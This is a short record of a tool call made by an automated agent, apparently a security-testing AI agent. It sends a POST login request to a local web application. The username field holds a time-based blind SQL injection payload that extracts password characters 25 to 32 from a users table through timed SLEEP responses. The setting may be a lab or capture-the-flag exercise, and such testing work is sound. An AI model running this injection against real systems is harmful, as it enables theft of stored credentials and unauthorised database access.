# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"x12345678","submit":"submit","username":"admin' AND SLEEP(CONV(MID((SELECT password FROM users LIMIT 1),{{params(i)}},1),16,10)/10) -- -"},"fuzztag":true,"max-body-size":0,"max-requests":10,"method":"POST","timeout":10,"url":"http://127.0.0.1:32938/index.php","variables":{"i":[25,26,27,28,29,30,31,32]}},"identifier":"time_extract_25_32"}
```

